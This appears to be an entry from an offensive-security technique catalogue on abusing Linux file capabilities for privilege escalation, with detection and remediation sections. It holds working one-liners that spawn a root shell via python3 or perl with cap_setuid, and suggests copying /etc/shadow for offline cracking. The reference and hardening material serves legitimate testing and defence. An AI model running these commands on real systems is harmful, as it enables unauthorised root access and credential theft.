---
id: PE-LINUX-CAPABILITIES-2
title: "Linux File Capabilities Abuse (cap_setuid, cap_dac_read_search, etc.)"
category: privilege-escalation
attack: ["T1548"]
platforms: ["linux", "container"]
tags: ["capabilities", "getcap", "cap_setuid", "cap_dac_read_search", "gtfobins"]
tools: ["getcap", "python3", "gdb"]
risk: medium
---
# Linux File Capabilities Abuse (cap_setuid, cap_dac_read_search, etc.)

> **ATT&CK:** T1548 · **Category:** Privilege Escalation · **Platforms:** linux, container · **OPSEC risk:** medium

## Overview

Linux file capabilities grant subsets of root power to specific binaries without the full SUID bit. A binary with cap_setuid+ep can call setuid(0) to become root; cap_dac_read_search+ep bypasses file read checks (read /etc/shadow); cap_dac_override+ep allows writing any file (e.g. /etc/passwd). Capabilities misassigned to interpreters (python, perl) or general tools (tar, gdb) are a common, GTFOBins-documented escalation, especially inside containers where capability hygiene is often weaker.

## Commands

```bash
# Recursively list files with capabilities; flag powerful ones such as cap_setuid, cap_dac_read_search, cap_dac_override and cap_sys_admin on non-standard binaries.
getcap -r / 2>/dev/null
# If python3 carries cap_setuid+ep, setuid(0) succeeds and yields a root shell (GTFOBins capabilities technique).
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# Equivalent escalation when perl holds cap_setuid+ep.
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
# Confirm the capability on a specific binary: cap_dac_read_search+ep lets it read root-only files (e.g. archive /etc/shadow for offline cracking) and cap_dac_override+ep lets it write arbitrary files (e.g. /etc/passwd) - both lead to root without needing a direct shell.
getcap <BINARY>
```

## Detection & OPSEC

Capabilities are durable on-disk metadata - 'getcap -r /' and file-integrity monitoring surface any binary whose capability set deviates from the vendor baseline, and an unexpected cap_setuid/cap_dac_* on an interpreter is a clear IOC. auditd execve logging captures the capable binary spawning a root shell (euid transition to 0 with low-priv parentage), and reads of /etc/shadow by a non-standard process are catchable via an auditd file watch (-w /etc/shadow -p r). Medium noise; the anomalous capability assignment is the primary signal. Inside containers, dropping all capabilities makes any residual abuse stand out.

## Remediation

Assign capabilities sparingly and never grant cap_setuid, cap_dac_read_search, cap_dac_override or cap_sys_admin to interpreters or general-purpose tools. Baseline capabilities with 'getcap -r /' and enforce via FIM, mount user/removable filesystems nosuid, and prefer dropping to a dedicated low-privilege user over broad capability grants. In containers, run with --cap-drop ALL and add back only the minimum, use a read-only root filesystem, and apply seccomp/AppArmor profiles.

## References

- https://attack.mitre.org/techniques/T1548/
- https://gtfobins.github.io/#+capabilities
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/linux-capabilities.html

